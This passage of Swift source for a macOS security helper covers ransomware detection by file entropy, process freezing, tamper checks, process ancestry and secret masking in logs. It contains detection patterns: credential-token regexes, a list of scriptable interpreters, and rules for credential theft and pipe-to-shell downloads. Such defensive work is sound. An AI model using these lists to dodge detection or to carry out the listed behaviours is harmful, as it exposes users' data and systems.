    /// Deadfall's own code: this helper, or the installed app while only root can change it. Not its team: on a Mac where
    /// codesign uses your signing key without asking, anything running as you can sign itself as Deadfall's.
    /// ponytail: a copy you run from build/ isn't Deadfall here, so with protection on, it gets caught writing the data folder.
    func ours(_ p: Proc) -> Bool {
        guard p.signingID.hasPrefix("local.deadfall."), !p.exe.isEmpty else { return false }
        if p.exe == selfExe { return true }
        var st = stat()
        return p.exe == appExe && (!cfg.app.hasPrefix("/Applications/")       // outside Applications it's yours to change anyway
                                   || (lstat(appExe, &st) == 0 && st.st_uid == 0 && st.st_mode & 0o022 == 0))
    }
}

/// Groups allowed to change Deadfall's pieces, until when: the scripts that wrote the marker.
var applyingGroups: [Int32: Date] = [:]

/// macOS's own read-only volume, where everything is Apple's.
func sealed(_ path: String) -> Bool {
    ["/System/", "/usr/", "/bin/", "/sbin/"].contains(where: path.hasPrefix) && !path.hasPrefix("/usr/local/")
}

/// A running process as an event would describe it. Its team comes unchecked from its signature; callers that trust it check it.
func procAt(_ pid: Int32) -> Proc {
    let exe = execPath(pid)
    var p = Proc(pid: pid, exe: exe, platform: sealed(exe))
    var code: SecStaticCode?, info: CFDictionary?
    if isCode(exe), SecStaticCodeCreateWithPath(URL(fileURLWithPath: exe) as CFURL, [], &code) == errSecSuccess, let code,
       SecCodeCopySigningInformation(code, SecCSFlags(rawValue: kSecCSSigningInformation), &info) == errSecSuccess, let d = info as? [String: Any] {
        p.signingID = d[kSecCodeInfoIdentifier as String] as? String ?? ""
        p.teamID = d[kSecCodeInfoTeamIdentifier as String] as? String ?? ""
    }
    return p
}

// MARK: - Ransomware

/// Counts, per process, files in the user's folders that were just written and now read as ciphertext.
final class WriteWatch {
    static let window: TimeInterval = 20
    static let threshold = 8
    /// Apple tools a ransomware script can drive. Other Apple processes (Photos, iCloud) are trusted.
    static let scriptable: Set<String> = ["openssl", "python3", "perl", "ruby", "osascript", "node", "bash", "sh", "zsh"]
    /// File formats that are compressed by design, so high entropy is normal. Checked against the first bytes.
    static let magics: [[UInt8]] = [
        [0x50, 0x4B], [0x1F, 0x8B], [0x89, 0x50, 0x4E, 0x47], [0xFF, 0xD8, 0xFF], [0x37, 0x7A, 0xBC, 0xAF],
        [0xFD, 0x37, 0x7A, 0x58, 0x5A], [0x28, 0xB5, 0x2F, 0xFD], [0x1A, 0x45, 0xDF, 0xA3], [0x49, 0x49, 0x2A, 0x00],
        [0x4D, 0x4D, 0x00, 0x2A], [0xCF, 0xFA, 0xED, 0xFE], [0xCA, 0xFE, 0xBA, 0xBE],
    ] + ["%PDF", "GIF8", "RIFF", "OggS", "fLaC", "ID3", "Rar!", "BZh", "bplist", "SQLite format 3", "encrcdsa", "8BPS", "wOF"]
        .map { Array($0.utf8) }

    private var seen: [Int32: [String: Date]] = [:]

    /// Records a ciphertext write and returns how many distinct files this process wrote in the window.
    func record(_ pid: Int32, _ path: String, now: Date = Date()) -> Int {
        if seen.count > 512 { seen = seen.filter { $0.value.values.contains { now.timeIntervalSince($0) < Self.window } } }
        var files = seen[pid, default: [:]].filter { now.timeIntervalSince($0.value) < Self.window }
        files[path] = now
        seen[pid] = files
        return files.count
    }

    func forget(_ pid: Int32) { seen[pid] = nil }

    static func looksEncrypted(_ path: String) -> Bool {
        let fd = Darwin.open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC)
        guard fd >= 0 else { return false }
        defer { close(fd) }
        var st = stat()
        guard fstat(fd, &st) == 0, st.st_mode & S_IFMT == S_IFREG else { return false }
        var buf = [UInt8](repeating: 0, count: 4096)
        let n = read(fd, &buf, buf.count)
        guard n >= 2048 else { return false }            // entropy of fewer bytes is too noisy
        let head = buf.prefix(n)
        if magics.contains(where: head.starts(with:)) || head.dropFirst(4).starts(with: Array("ftyp".utf8)) { return false }
        return entropy(head) > 7.8                        // random data scores ~7.95 at 4 KB; text and code score under 6
    }

    static func entropy(_ bytes: ArraySlice<UInt8>) -> Double {
        var counts = [Int](repeating: 0, count: 256)
        for b in bytes { counts[Int(b)] += 1 }
        let n = Double(bytes.count)
        return counts.reduce(0.0) { $1 == 0 ? $0 : $0 - Double($1) / n * log2(Double($1) / n) }
    }
}

// MARK: - Response

func execPath(_ pid: Int32) -> String {
    var buf = [CChar](repeating: 0, count: 4096)
    return proc_pidpath(pid, &buf, UInt32(buf.count)) > 0 ? String(cString: buf) : ""
}

/// This helper, wherever it was started from.
let selfExe = execPath(getpid())
/// The developer team that signed this helper, and so Deadfall. Empty for an ad-hoc build.
let ownTeam: String = { guard let s = signer(selfExe), !["apple", "adhoc", "self-signed"].contains(s) else { return "" }; return s }()
/// The eslogger this helper reads, once started.
var esPID: Int32 = 0

let finderPath = "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder"
let appleProtected: Set<String> = ["Finder", "Dock", "WindowServer", "loginwindow", "SystemUIServer", "launchd", "kernel_task", "Terminal"]
let terminals: Set<String> = ["iTerm2", "Ghostty", "ghostty", "Warp", "stable"]

/// What Deadfall never freezes: macOS's desktop and Terminal, third-party terminals, and this helper and its eslogger.
/// Apple's names count only for Apple's own binaries and a terminal needs a real developer signature,
/// so a /tmp/Terminal or a program named eslogger is frozen like anything else.
func isProtected(_ p: Proc) -> Bool {
    if p.exe == selfExe || p.exe == "/usr/bin/eslogger" { return true }
    if appleProtected.contains(p.name) { return p.platform }
    if terminals.contains(p.name) { return !p.teamID.isEmpty && signer(p.exe) == p.teamID }
    return false
}

func pids(named name: String) -> [Int32] {
    var list = [Int32](repeating: 0, count: 8192)
    let n = proc_listallpids(&list, Int32(list.count * MemoryLayout<Int32>.size))
    return list.prefix(Int(max(n, 0))).filter { $0 > 0 && (execPath($0) as NSString).lastPathComponent == name }
}

/// Frozen process groups, with their leader's program, so a group number reused later isn't mistaken for one.
var frozenGroups: [Int32: String] = [:]

/// After a restart (applying settings, or a crash): groups an earlier run froze that are still paused, so letting them
/// go behind your back is still caught. Only while the program caught is still there and paused, under the same group.
func restoreFrozenGroups(from log: String = incidentsPath) {
    guard let text = try? String(contentsOfFile: log, encoding: .utf8) else { return }
    for line in text.split(separator: "\n") where line.contains("\"frozen\"") {
        guard let d = (try? JSONSerialization.jsonObject(with: Data(line.utf8))) as? [String: Any],
              d["action"] as? String == "frozen", d["scope"] as? String == "group",
              let pid = (d["pid"] as? Int).map(Int32.init(truncatingIfNeeded:)), let g = (d["pgid"] as? Int).map(Int32.init(truncatingIfNeeded:)),
              g > 1, getpgid(pid) == g, stillFrozen(pid), execPath(pid) == d["exe"] as? String else { continue }
        frozenGroups[g] = execPath(g)
    }
}

/// Freezes the offender. Returns (froze, id, scope) where scope is "group" or "process".
/// `orGroup`: if it already exited, as /bin/kill does right after sending its signal, freeze the group it ran in.
func freeze(_ p: Proc, orGroup: Bool = false) -> (Bool, Int32, String) {
    if p.exe == finderPath && p.platform {
        // AppleScript drives Finder to grab files; freeze the scripts, not the desktop.
        var any = false
        for s in pids(named: "osascript") { let g = getpgid(s); if g > 1, killpg(g, SIGSTOP) == 0 { any = true; frozenGroups[g] = execPath(g) } }
        return (any, 0, "scripts")
    }
    guard p.pid > 1, !isProtected(p) else { return (false, p.pid, "process") }
    // The pid must still be the program the event named, or it exited and the number was reused.
    let alive = (execPath(p.pid) as NSString).lastPathComponent == p.name
    guard alive || (orGroup && p.group > 1) else { return (false, p.pid, "process") }
    let group = alive ? getpgid(p.pid) : p.group
    guard group > 1, group != getpgrp() else { return (false, p.pid, "process") }
    if isProtected(procAt(group)) {                            // shares a group with something we must not stop
        return alive ? (kill(p.pid, SIGSTOP) == 0, p.pid, "process") : (false, p.pid, "process")
    }
    frozenGroups[group] = execPath(group)
    return (killpg(group, SIGSTOP) == 0, group, "group")
}

let iso = ISO8601DateFormatter()

/// Appends as root without following a symlink planted in place of the log.
func append(_ path: String, _ data: Data) {
    let fd = Darwin.open(path, O_WRONLY | O_APPEND | O_CREAT | O_NOFOLLOW | O_CLOEXEC, 0o644)
    guard fd >= 0 else { return }
    defer { close(fd) }
    _ = data.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
}

/// Root writes here, so it must be a real directory only root can write to.
func supportDirIsSafe() -> Bool {
    var st = stat()
    return lstat(supportDir, &st) == 0 && st.st_mode & S_IFMT == S_IFDIR && st.st_uid == 0 && st.st_mode & 0o022 == 0
}

func writeStatus(_ state: String, _ message: String = "") {
    let d: [String: Any] = ["state": state, "message": message, "pid": getpid(), "time": iso.string(from: Date())]
    guard let data = try? JSONSerialization.data(withJSONObject: d) else { return }
    FileManager.default.createFile(atPath: statusPath, contents: data, attributes: [.posixPermissions: 0o644])
}

func consoleUID(_ fallback: uid_t) -> uid_t {
    var st = stat()
    return stat("/dev/console", &st) == 0 && st.st_uid != 0 ? st.st_uid : fallback
}

/// An access list can let you write to a root-owned file whatever its mode says.
func hasACL(_ path: String) -> Bool {
    guard let acl = acl_get_link_np(path, ACL_TYPE_EXTENDED) else { return false }
    acl_free(UnsafeMutableRawPointer(acl))
    return true
}

/// Whether code running as you could change Deadfall's app: it must be root's, closed to writes, and signed like this helper.
/// nil when it's safe. Otherwise Apply could hand your password to a replaced app.
func appProblem(_ cfg: Config) -> String? {
    guard !cfg.app.isEmpty else { return nil }
    guard cfg.app.hasPrefix("/Applications/") else {
        return "Deadfall runs from a folder other programs can change. Move it to Applications, then turn protection off and on."
    }
    for path in [cfg.app, cfg.app + "/Contents", cfg.app + "/Contents/MacOS", cfg.app + "/Contents/MacOS/Deadfall"] {
        var st = stat()
        guard lstat(path, &st) == 0, st.st_uid == 0, st.st_mode & 0o022 == 0, !hasACL(path) else {
            return "Deadfall's app can be changed by other programs. Turn protection off and on to fix it."
        }
    }
    return signer(cfg.app) == signer(selfExe) ? nil : "Deadfall's app isn't signed by the same developer as its helper. Reinstall Deadfall."
}

var warnedReplaced = false

/// Brings Deadfall forward, by its path, and only once it checks out: LaunchServices could pick a look-alike by bundle ID.
func surfaceApp(_ cfg: Config) {
    var args = ["asuser", String(consoleUID(cfg.uid)), "/usr/bin/open"]
    if cfg.app.isEmpty {
        args += ["-b", cfg.bundle]                              // installed before the helper knew the app's path
    } else if !cfg.app.hasPrefix("/Applications/") || appProblem(cfg) == nil {
        // ponytail: a copy outside Applications is yours to change anyway, so it's opened unchecked, as before.
        args += ["-a", cfg.app]
    } else {
        if !warnedReplaced { recordAlert("Deadfall's app was replaced", "Don't type your password into it. Reinstall Deadfall from a copy you trust.", exe: cfg.app) }
        warnedReplaced = true
        return
    }
    let p = Process()
    p.executableURL = URL(fileURLWithPath: "/bin/launchctl")
    p.arguments = args
    try? p.run()
}

/// What a freezing rule does right now: the user's choice, or alert only while learning mode lasts.
func responseMode(_ cfg: Config, _ now: Date = Date()) -> String {
    now.timeIntervalSince1970 < cfg.alertUntil ? "alert" : cfg.response
}

/// Ends what freeze() stopped. SIGKILL works on stopped processes.
func end(_ scope: String, _ id: Int32) {
    switch scope {
    case "group": killpg(id, SIGKILL)
    case "scripts": for s in pids(named: "osascript") { let g = getpgid(s); if g > 1 { killpg(g, SIGKILL) } }
    default: kill(id, SIGKILL)
    }
}

func stillFrozen(_ pid: Int32) -> Bool {
    var info = proc_bsdinfo()
    let size = Int32(MemoryLayout<proc_bsdinfo>.size)
    return proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &info, size) == size && info.pbi_status == UInt32(SSTOP)
}

func record(_ fields: [String: Any]) {
    if var data = try? JSONSerialization.data(withJSONObject: fields) {
        data.append(0x0A)
        append(incidentsPath, data)
    }
}

/// A critical alert about Deadfall itself, not tied to a process. Also written to /Library/Logs/deadfalld.log.
func recordAlert(_ title: String, _ detail: String, exe: String = "") {
    FileHandle.standardError.write(Data("deadfalld: \(title). \(detail)\n".utf8))
    record(["id": UUID().uuidString, "time": iso.string(from: Date()), "severity": Severity.critical.rawValue, "rule": "tamper",
            "title": title, "detail": detail, "pid": 0, "pgid": 0, "scope": "process", "exe": exe, "team": "",
            "platform": sealed(exe), "target": exe, "action": "alert"])
}

func respond(_ cfg: Config, _ p: Proc, _ v: Verdict) {
    var froze = false, id = p.pid, scope = "process"
    let repeatHit = frozenGroups[getpgid(p.pid)] != nil
    if v.refreeze > 1 { killpg(v.refreeze, SIGSTOP) }
    if v.rule == "tamper" {
        if v.target == selfExe { refusedStop = Date() }
        FileHandle.standardError.write(Data("deadfalld: \(v.title). \(v.detail)\n".utf8))     // /Library/Logs/deadfalld.log, in case the catch log goes
    }
    if v.resume > 1 { kill(v.resume, SIGCONT) }
    let mode = responseMode(cfg)
    if v.freeze && mode != "alert" { (froze, id, scope) = freeze(p, orGroup: v.rule == "tamper") }
    // How it got started, read after the freeze (so it never delays one) and before an end, while it's all still there.
    // Two seconds at most: a file in the chain can sit on a network disk that stopped answering.
    var story: (chain: [[String: Any]], responsible: [String: Any]?) = ([], nil)
    if let s = bounded(2, { storyline(p) }) { story = s } else {
        FileHandle.standardError.write(Data("deadfalld: reading what led to \(p.name) took too long, so the catch is recorded without it.\n".utf8))
    }
    if froze && mode == "end" { end(scope, id) }
    let incident = UUID().uuidString
    let action = froze ? (mode == "end" ? "ended" : "frozen") : (v.freeze && mode != "alert" ? "freeze-failed" : "alert")
    var fields: [String: Any] = [
        "id": incident, "time": iso.string(from: Date()), "severity": v.severity.rawValue,
        "rule": v.rule, "title": v.title, "detail": v.detail, "pid": p.pid, "pgid": id, "scope": scope,
        "exe": p.exe, "team": p.teamID, "platform": p.platform, "target": v.target, "action": action,
        "did": Engine.did[v.rule] ?? v.title, "chain": story.chain,
    ]
    if let r = story.responsible { fields["responsible"] = r }
    record(fields)
    if action == "frozen" && cfg.endAfter > 0 {
        // Nobody answered in time: end it, and say so with a line the app reads as this incident's outcome.
        DispatchQueue.global().asyncAfter(deadline: .now() + cfg.endAfter) {
            guard scope == "scripts" || stillFrozen(id) else { return }      // resumed by the user, or already gone
            end(scope, id)
            for k in ["did", "chain", "responsible"] { fields[k] = nil }      // the story belongs to the catch, not its ending
            fields["id"] = UUID().uuidString
            fields["time"] = iso.string(from: Date())
            fields["rule"] = "auto-end"
            fields["severity"] = Severity.low.rawValue
            fields["target"] = incident
            fields["action"] = "ended"
            record(fields)
        }
    }
    if (v.severity == .critical || v.severity == .high) && !repeatHit {
        // After a tamper, give a killed app a second to be gone, or open would only find the dying one.
        if v.rule == "tamper" { DispatchQueue.global().asyncAfter(deadline: .now() + 1) { surfaceApp(cfg) } } else { surfaceApp(cfg) }
    }
}

// MARK: - Storyline: the programs that led to a catch

extension Engine {
    /// What each rule caught a program doing, in plain words, recorded with every catch. Every rule has them: the
    /// self-test fails on a rule it raises that isn't here, and the app's self-test checks each has an outcome and a checklist.
    static let did: [String: String] = [
        "decoy": "opened a decoy that only something hunting for passwords would look for",
        "guarded-file": "read a file you guarded without being the app it belongs to",
        "browser-credentials": "read a browser's saved passwords or cookies without being that browser",
        "fake-password-prompt": "showed a fake password prompt to capture your login password",
        "password-check": "tested a password against your Mac account",
        "browser-key": "asked the keychain for the key that unlocks your browser's saved passwords",
        "finder-file-grab": "told Finder to copy your files",
        "archive-upload": "started uploading a packed archive from a temporary folder",
        "ransomware": "rewrote many of your files with scrambled data within seconds",
        "crypto-miner": "started mining cryptocurrency",
        "hidden-home-binary": "ran a hidden, unsigned program from your home folder",
        "pipe-to-shell": "downloaded a script and ran it straight away",
        "unsigned-temp": "ran an unsigned program from a folder any program can write to",
        "terminal-killed": "closed Terminal from a script",
        "gatekeeper-off": "tried to turn off Gatekeeper",
        "gatekeeper-override": "was opened after macOS warned it couldn't be checked",
        "persistence": "set something to start every time you log in",
        "xprotect": "was flagged by Apple's own malware scanner",
        "new-user": "created a new user account",
        "screen-sharing": "let someone view or control this screen from another device",
        "tamper": "tried to stop, pause or change Deadfall",
    ]
}

/// A process's arguments as macOS keeps them (KERN_PROCARGS2): argc, the program's path, padding, the arguments, then
/// the environment, which is never read.
func procArgs(_ buf: [UInt8]) -> [String] {
    guard buf.count > 4 else { return [] }
    let argc = Int(buf.withUnsafeBytes { $0.loadUnaligned(as: Int32.self) })
    var i = 4, out: [String] = []
    while i < buf.count && buf[i] != 0 { i += 1 }        // the program's path
    while i < buf.count && buf[i] == 0 { i += 1 }        // padding
    while out.count < argc && i < buf.count {
        let start = i
        while i < buf.count && buf[i] != 0 { i += 1 }
        out.append(String(decoding: buf[start..<i], as: UTF8.self))
        i += 1
    }
    return out
}

func procArgs(_ pid: Int32) -> [String] {
    var mib: [Int32] = [CTL_KERN, KERN_PROCARGS2, pid], size = 0
    guard sysctl(&mib, 3, nil, &size, nil, 0) == 0, size > 4 else { return [] }
    var buf = [UInt8](repeating: 0, count: size)
    guard sysctl(&mib, 3, &buf, &size, nil, 0) == 0 else { return [] }
    return procArgs(Array(buf.prefix(size)))
}

/// The patterns `masked` uses, compiled once: the event loop masks arguments for every catch.
enum Mask {
    static let name = #"[\w.-]*(?:pass(?:word|wd|phrase)?|pwd|secret|token|api[-_]?key|access[-_]?key|private[-_]?key|auth\w*|credential|cookie|session|signature)[\w.-]*"#
    static func re(_ p: String, anyCase: Bool = true) -> NSRegularExpression { try! NSRegularExpression(pattern: p, options: anyCase ? [.caseInsensitive] : []) }
    static let flag = re("^--?" + name + "$")                                                     // --password hunter2
    // --token=x, ?sig=x, KEY='a b'. Not token=$(curl …|sh): that's a command, and hiding it would hide what ran.
    static let assigned = re("(" + name + #"=)(?:'[^']*'|"[^"]*"|[^&\s;|()$'"`]+)"#)
    /// A value as a shell writes it: quoted, or up to the next space or shell symbol.
    static let value = #"(?:'[^']*'|"[^"]*"|[^\s;|&]+)"#
    /// Tools whose -p, -P, -k or -K is a password: security unlock-keychain -p, sshpass -p, zip -P, openssl -k.
    static let tools: Set<String> = ["security", "sshpass", "zip", "unzip", "openssl"]
    /// The same inside a command string, as sh -c or osascript's do shell script gets it: a secret-named flag's value,
    /// those tools' passwords, the password dscl authonly tests, and AppleScript's password "…".
    static let inline = re("(" + [#"\s--?"# + name + #"\s+"#, #"\b(?:"# + tools.sorted().joined(separator: "|") + #")\b[^;|&\n]*?\s-[pk]\s+"#,
                                  #"\bauthonly\s+"# + value + #"\s+"#, #"\bpassword\s+(?=\\?")"#].joined(separator: "|") + ")" + value)
    /// echo '<password>' | sudo -S: what's echoed into sudo -S is the password.
    static let piped = re(#"(\b(?:echo|printf)\s)(?:'[^']*'|"[^"]*"|[^;|&\n'"])*(\|\s*sudo\s(?:\s*-\w+)*?\s*-\w*S)"#, anyCase: false)
    static let userinfo = re(#"(://[^/:@\s]+:)[^@/\s]+@"#)                                       // https://me:pw@host
    static let userpass = re(#"^([^:]*:).+$"#)                                                    // curl -u me:pw
    static let header = re(#"^((?:authorization|cookie|x-api-key|[\w-]*token)\s*:\s*(?:bearer\s+|basic\s+)?).+$"#)
    static let shapes = re([#"AKIA[0-9A-Z]{16}"#, #"ASIA[0-9A-Z]{16}"#, #"gh[pousr]_[A-Za-z0-9]{20,}"#, #"github_pat_\w{20,}"#, #"xox[abprs]-[\w-]{10,}"#,
                            #"sk-[\w-]{20,}"#, #"eyJ[\w-]{8,}\.[\w-]{8,}\.[\w-]{8,}"#, #"-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*"#].joined(separator: "|"), anyCase: false)
    static let opaque = re(#"^[A-Za-z0-9+/=_-]{40,}$"#)

    static func sub(_ r: NSRegularExpression, _ s: String, _ with: String) -> String {
        r.stringByReplacingMatches(in: s, range: NSRange(s.startIndex..., in: s), withTemplate: with)
    }
    static func hits(_ r: NSRegularExpression, _ s: String) -> Bool { r.firstMatch(in: s, range: NSRange(s.startIndex..., in: s)) != nil }
}

/// Arguments fit for the catch log: anything that looks like a secret becomes •••, and long ones are cut short.
/// ponytail: shape-based, so a secret in a shape it doesn't know (a bare password as an argument) is kept. Every account
/// on this Mac can read the log, so arguments stay out of what goes to Telegram and Obsidian.
func masked(_ raw: [String]) -> [String] {
    // Only the first 160 are kept; masking 40 more first means a secret cut in half there is still caught. Counted in
    // Unicode scalars before any pattern runs: one letter with thousands of accents on it is a single Character, and
    // the patterns would crawl through every accent.
    let args = raw.map { String(String.UnicodeScalarView($0.unicodeScalars.prefix(200))) }
    let authonly = args.firstIndex { $0.lowercased().hasSuffix("authonly") }       // dscl . authonly <user> <password>
    let tool = args.first.map { ($0 as NSString).lastPathComponent } ?? ""
    let addsPassword = tool == "security" && args.contains { $0.hasPrefix("add-") }
    var out: [String] = [], total = 0
    for (k, arg) in args.enumerated() {
        let prev = k > 0 ? args[k - 1] : ""
        var s = arg
        if (prev.hasPrefix("-") && prev.count < 64 && Mask.hits(Mask.flag, prev)) || (authonly.map { k > $0 + 1 } ?? false) || (addsPassword && prev == "-w")
            || (Mask.tools.contains(tool) && ["-p", "-P", "-k", "-K"].contains(prev)) {
            s = "•••"
        } else {
            // Each pattern only where it could match: most arguments are short and plain.
            if s.contains(" ") { s = Mask.sub(Mask.inline, Mask.sub(Mask.piped, s, "$1••• $2"), "$1•••") }
            if ["-u", "--user", "-U", "--proxy-user"].contains(prev) { s = Mask.sub(Mask.userpass, s, "$1•••") }
            if s.contains("=") { s = Mask.sub(Mask.assigned, s, "$1•••") }
            if s.contains("://") { s = Mask.sub(Mask.userinfo, s, "$1•••@") }
            if s.contains(":") { s = Mask.sub(Mask.header, s, "$1•••") }
            if s.count >= 20 { s = Mask.sub(Mask.shapes, s, "•••") }
            // A long opaque string that mixes cases and digits, and isn't a path: a key of some kind.
            if s.count >= 40, !s.hasPrefix("/"), !s.hasPrefix("~"), Mask.hits(Mask.opaque, s),
               s.contains(where: \.isUppercase), s.contains(where: \.isLowercase), s.contains(where: \.isNumber) {
                s = "•••"
            }
        }
        if arg.unicodeScalars.count > 160 && s != "•••" { s = String(String.UnicodeScalarView(s.unicodeScalars.prefix(160))) + "…" }
        if total > 800 { out.append("…and \(args.count - k) more"); break }
        total += s.unicodeScalars.count
        out.append(s)
    }
    return out
}

func xattr(_ path: String, _ name: String) -> Data? {
    let n = getxattr(path, name, nil, 0, 0, XATTR_NOFOLLOW)
    guard n > 0 else { return nil }
    var buf = [UInt8](repeating: 0, count: n)
    return getxattr(path, name, &buf, n, 0, XATTR_NOFOLLOW) == n ? Data(buf) : nil
}

/// Where a program was downloaded from: its quarantine stamp, and the address the browser saved, on the file or its app.
func downloadOrigin(_ exe: String) -> (quarantine: String?, from: String?) {
    var paths = [exe]
    if let r = exe.range(of: ".app/") { paths.append(String(exe[..<r.lowerBound]) + ".app") }       // the outer app, as downloaded
    var q: String?, from: String?
    for p in paths {
        q = q ?? xattr(p, "com.apple.quarantine").map { String(decoding: $0, as: UTF8.self) }
        from = from ?? xattr(p, "com.apple.metadata:kMDItemWhereFroms")
            .flatMap { (try? PropertyListSerialization.propertyList(from: $0, format: nil)) as? [String] }?.first.map { masked([$0])[0] }
    }
    return (q, from)
}

/// Signers by file and version, so a burst of catches from one program checks its signature once.
var signers: [String: String] = [:]
func signerLabel(_ path: String) -> String {
    var st = stat()
    guard !path.isEmpty, lstat(path, &st) == 0 else { return "gone" }
    let key = "\(path)|\(st.st_ino)|\(st.st_ctimespec.tv_sec).\(st.st_ctimespec.tv_nsec)"
    if let s = signers[key] { return s }
    if signers.count > 512 { signers = [:] }
    // ponytail: quick, so a program changed after signing still shows its signer's name here; catching that is the scanner's job.
    let s = signer(path, quick: true) ?? "unsigned"
    signers[key] = s
    return s
}

/// Programs already read, by pid, start time and path, so a burst of catches from one process tree reads each once.
var storyNodes: [String: [String: Any]] = [:]

/// One running process as the storyline records it, and its parent. Full info needs root for other users' processes;
/// short info still gives the name and parent, so the self-test, run as you, gets up to launchd too.
func storyNode(_ pid: Int32) -> (node: [String: Any], ppid: Int32)? {
    func text<T>(_ t: T) -> String { withUnsafeBytes(of: t) { String(decoding: $0.prefix { $0 != 0 }, as: UTF8.self) } }
    var info = proc_bsdinfo(), short = proc_bsdshortinfo()
    let full = proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &info, Int32(MemoryLayout<proc_bsdinfo>.size)) == Int32(MemoryLayout<proc_bsdinfo>.size)
    guard full || proc_pidinfo(pid, PROC_PIDT_SHORTBSDINFO, 0, &short, Int32(MemoryLayout<proc_bsdshortinfo>.size)) == Int32(MemoryLayout<proc_bsdshortinfo>.size)
    else { return nil }
    let exe = execPath(pid), ppid = Int32(bitPattern: full ? info.pbi_ppid : short.pbsi_ppid)
    let key = full ? "\(pid)|\(info.pbi_start_tvsec).\(info.pbi_start_tvusec)|\(exe)" : ""
    if let n = storyNodes[key] { return (n, ppid) }
    var n: [String: Any] = ["pid": Int(pid), "name": exe.isEmpty ? text(full ? info.pbi_comm : short.pbsi_comm) : (exe as NSString).lastPathComponent,
                            "exe": exe, "signer": exe.isEmpty ? "unknown" : signerLabel(exe)]
    if full { n["started"] = iso.string(from: Date(timeIntervalSince1970: TimeInterval(info.pbi_start_tvsec))) }
    let args = masked(procArgs(pid))
    if !args.isEmpty { n["args"] = args }
    let (q, from) = downloadOrigin(exe)
    if let q { n["quarantine"] = q }
    if let from { n["from"] = from }
    if full {
        if storyNodes.count > 256 { storyNodes = [:] }
        storyNodes[key] = n
    }
    return (n, ppid)
}

/// The programs that led to `p`, launchd first and `p` last, plus the one macOS holds responsible when it isn't among them.
/// A program already gone (an alert about a tool that ran for a millisecond) is described from the event, and the
/// walk goes on from its parent.
func storyline(_ p: Proc) -> (chain: [[String: Any]], responsible: [String: Any]?) {
    var out: [[String: Any]] = [], pid = p.pid, seen = Set<Int32>()
    if p.pid > 0, !p.exe.isEmpty, execPath(p.pid) != p.exe {
        out.append(["pid": Int(p.pid), "name": p.name, "exe": p.exe, "gone": true,
                    "signer": p.platform ? "apple" : p.teamID.isEmpty ? signerLabel(p.exe) : p.teamID])
        seen.insert(p.pid)
        pid = p.ppid
    }
    while pid > 0, out.count < 32, seen.insert(pid).inserted, let (n, parent) = storyNode(pid) {
        out.append(n)
        pid = parent
    }
    // Caught starting: the arguments the kernel recorded then, not what the program says now. It can rewrite its own.
    if let a = p.args, out.first?["pid"] as? Int == Int(p.pid) { out[0]["args"] = masked(a) }
    let r = p.responsible > 1 && !seen.contains(p.responsible) ? storyNode(p.responsible)?.node : nil
    return (out.reversed(), r)
}

/// Held while a storyline is being read, so only one runs at a time and one that's stuck isn't queued behind.
let storyFree = DispatchSemaphore(value: 1)

/// Runs `work` off the event loop and waits `within` seconds for it; nil when it takes longer, or when the one before
/// it is still stuck (on a network disk that stopped answering, say). The event loop must always go on to the next event.
func bounded<T>(_ within: TimeInterval, _ work: @escaping () -> T) -> T? {
    guard storyFree.wait(timeout: .now()) == .success else { return nil }
    let done = DispatchSemaphore(value: 0)
    var out: T?
    DispatchQueue.global().async { out = work(); storyFree.signal(); done.signal() }
    return done.wait(timeout: .now() + within) == .success ? out : nil
}

// MARK: - Stream

/// Byte patterns that make a line worth decoding. Everything else is skipped with memmem,
/// which keeps the cost of watching every file open on the system low.
func needles(_ cfg: Config) -> [[UInt8]] {
    // Deadfall's own pieces, for the tamper rules. Never the whole data folder: caged apps work in there.
    let data = (cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/") + "Library/Application Support/Deadfall"
    let own = [helperPath, plistPath, incidentsPath, statusPath, rootSettingsPath, markerPath, supportDir + "\"",
               data + "\"", data + "/deadfall.sqlite", data + "/Rules", data + "/Quarantine"] + (cfg.app.isEmpty ? [] : [cfg.app])
        // Renaming onto a path that doesn't exist yet names its folder and file apart: {"dir":{"path":"/Applications"},"filename":"Deadfall.app"}
        + [helperPath, plistPath, cfg.app].filter { !$0.isEmpty }.map { "\"" + ($0 as NSString).lastPathComponent + "\"" }
    var n = Array(cfg.decoys) + cfg.guards.map(\.root) + Engine.credentialFiles + own
        + watchedEvents.filter { !fileEvents.contains($0) }.map { "\"\($0)\"" }
    n += n.map { $0.replacingOccurrences(of: "/", with: "\\/") }            // JSON may escape slashes
    return Array(Set(n)).map { Array($0.utf8) }
}

func interesting(_ line: UnsafePointer<CChar>, _ len: Int, _ needles: [[UInt8]]) -> Bool {
    for n in needles where n.withUnsafeBytes({ memmem(line, len, $0.baseAddress, n.count) != nil }) { return true }
    return false
}

/// Close events matter only when they land in the user's folders; changes, only in startup places, wallet apps and permission
/// records, and only when something was written: a close that wrote nothing isn't one.
func writeNeedles(_ e: Engine) -> (close: [[UInt8]], roots: [[UInt8]], changes: [[UInt8]], watched: [[UInt8]]) {
    func escaped(_ a: [String]) -> [[UInt8]] { Set(a + a.map { $0.replacingOccurrences(of: "/", with: "\\/") }).map { Array($0.utf8) } }
    return ([Array("\"close\"".utf8)], escaped(e.protectedRoots),
            ["\"modified\":true", "\"rename\"", "\"link\"", "\"clone\"", "\"truncate\""].map { Array($0.utf8) }, escaped(e.watchedNeedles))
}

var liveSources: [AnyObject] = []         // dispatch sources run() keeps for its whole life
/// When a tamper rule last caught something stopping this helper. A SIGTERM right then isn't obeyed.
var refusedStop = Date.distantPast

func run(_ cfg: Config) -> Never {
    try? FileManager.default.createDirectory(atPath: supportDir, withIntermediateDirectories: true,
                                             attributes: [.posixPermissions: 0o755])
    guard supportDirIsSafe() else {
        FileHandle.standardError.write("deadfalld: \(supportDir) is not a root-owned directory; refusing to write there\n".data(using: .utf8)!)
        sleep(10); exit(78)
    }
    let engine = Engine(cfg: cfg)
    let pats = needles(cfg), writePats = writeNeedles(engine), btmPats = [Array("\"btm_launch_item_".utf8)]
    restoreFrozenGroups()
    engine.rememberFootholds()
    refreshStartup(cfg)

    let es = Process()
    es.executableURL = URL(fileURLWithPath: "/usr/bin/eslogger")
    es.arguments = watchedEvents
    let out = Pipe(), err = Pipe()
    es.standardOutput = out
    es.standardError = err
